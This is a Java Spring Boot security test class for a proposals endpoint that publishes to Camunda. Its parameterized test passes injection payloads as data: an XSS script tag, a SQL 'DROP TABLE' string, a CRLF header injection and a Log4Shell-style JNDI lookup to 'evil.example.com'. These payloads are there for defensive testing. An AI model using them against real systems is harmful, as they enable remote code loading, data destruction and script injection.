package br.com.itau.conta.security;

import io.camunda.client.CamundaClient;
import io.camunda.client.api.CamundaFuture;
import io.camunda.client.api.command.PublishMessageCommandStep1;
import io.camunda.client.api.command.PublishMessageCommandStep1.PublishMessageCommandStep2;
import io.camunda.client.api.command.PublishMessageCommandStep1.PublishMessageCommandStep3;
import io.camunda.client.api.response.PublishMessageResponse;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;
import org.mockito.ArgumentCaptor;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.MediaType;
import org.springframework.test.context.bean.override.mockito.MockitoBean;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;

import java.math.BigDecimal;
import java.time.Duration;
import java.util.Map;

import static org.assertj.core.api.Assertions.assertThat;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.delete;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.patch;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.put;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

@SpringBootTest(properties = "camunda.client.enabled=false")
@AutoConfigureMockMvc
class PropostaSecurityTest {

    @Autowired
    private MockMvc mockMvc;

    @MockitoBean
    private CamundaClient camundaClient;

    private PublishMessageCommandStep3 step3;

    @BeforeEach
    @SuppressWarnings("unchecked")
    void setUpCamundaMock() {
        PublishMessageCommandStep1 step1 = mock(PublishMessageCommandStep1.class);
        PublishMessageCommandStep2 step2 = mock(PublishMessageCommandStep2.class);
        step3 = mock(PublishMessageCommandStep3.class);
        CamundaFuture<PublishMessageResponse> future = mock(CamundaFuture.class);

        when(camundaClient.newPublishMessageCommand()).thenReturn(step1);
        when(step1.messageName(anyString())).thenReturn(step2);
        when(step2.correlationKey(anyString())).thenReturn(step3);
        when(step3.messageId(any())).thenReturn(step3);
        when(step3.timeToLive(any(Duration.class))).thenReturn(step3);
        when(step3.variables(any(Map.class))).thenReturn(step3);
        when(step3.send()).thenReturn(future);
        when(future.join()).thenReturn(mock(PublishMessageResponse.class));
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "<script>alert('xss')</script>",
            "'; DROP TABLE propostas; --",
            "id-1\r\nInjected-Header: evil",
            "${jndi:ldap://evil.example.com/a}"
    })
    void shouldTreatInjectionPayloadsAsPlainDataWithoutHtmlReflection(String maliciousInput) throws Exception {
        String escaped = maliciousInput
                .replace("\\", "\\\\")
                .replace("\"", "\\\"")
                .replace("\r", "\\r")
                .replace("\n", "\\n");
        String payload = """
                {
                  "propostaId": "%s",
                  "cpf": "12345678901",
                  "nomeCliente": "Cliente Teste",
                  "rendaMensal": 3000.00
                }
                """.formatted(escaped);

        MvcResult result = mockMvc.perform(post("/propostas")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(payload))
                .andExpect(status().isAccepted())
                .andReturn();

        assertThat(result.getResponse().getContentType()).startsWith("text/plain");
        assertThat(result.getResponse().getContentAsString()).isEqualTo("Proposta enviada ao Zeebe: " + maliciousInput);

        @SuppressWarnings("unchecked")
        ArgumentCaptor<Map<String, Object>> captor = ArgumentCaptor.forClass(Map.class);
        verify(step3).variables(captor.capture());
        assertThat(captor.getValue().get("propostaId")).isEqualTo(maliciousInput);
    }

    @Test
    void shouldRejectDisallowedHttpMethodsOnPropostasEndpoint() throws Exception {
        mockMvc.perform(get("/propostas")).andExpect(status().isMethodNotAllowed());
        mockMvc.perform(put("/propostas").contentType(MediaType.APPLICATION_JSON).content("{}"))
                .andExpect(status().isMethodNotAllowed());
        mockMvc.perform(patch("/propostas").contentType(MediaType.APPLICATION_JSON).content("{}"))
                .andExpect(status().isMethodNotAllowed());
        mockMvc.perform(delete("/propostas")).andExpect(status().isMethodNotAllowed());
    }

    @Test
    void shouldRejectEmptyBodyAndNotLeakStackTrace() throws Exception {
        MvcResult result = mockMvc.perform(post("/propostas")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(""))
                .andExpect(status().isBadRequest())
                .andReturn();

        String body = result.getResponse().getContentAsString();
        assertThat(body).doesNotContain("Exception", "br.com.itau", "org.springframework");
    }

    @Test
    void shouldIgnoreUnknownJsonPropertiesSafely() throws Exception {
        String payload = """
                {
                  "propostaId": "prop-sec-01",
                  "cpf": "12345678901",
                  "nomeCliente": "Maria",
                  "rendaMensal": 5000.00,
                  "role": "ADMIN",
                  "approved": true
                }
                """;

        mockMvc.perform(post("/propostas")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(payload))
                .andExpect(status().isAccepted());

        @SuppressWarnings("unchecked")
        ArgumentCaptor<Map<String, Object>> captor = ArgumentCaptor.forClass(Map.class);
        verify(step3).variables(captor.capture());
        assertThat(captor.getValue()).containsExactlyInAnyOrderEntriesOf(Map.of(
                "propostaId", "prop-sec-01",
                "cpf", "12345678901",
                "nomeCliente", "Maria",
                "rendaMensal", new BigDecimal("5000.00")
        ));
    }

    @Test
    void shouldHandleLargePayloadWithoutServerCrash() throws Exception {
        String largeId = "A".repeat(65_536);
        String payload = """
                {
                  "propostaId": "%s",
                  "cpf": "12345678901",
                  "nomeCliente": "Maria",
                  "rendaMensal": 1500.00
                }
                """.formatted(largeId);

        mockMvc.perform(post("/propostas")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(payload))
                .andExpect(status().isAccepted());
    }
}
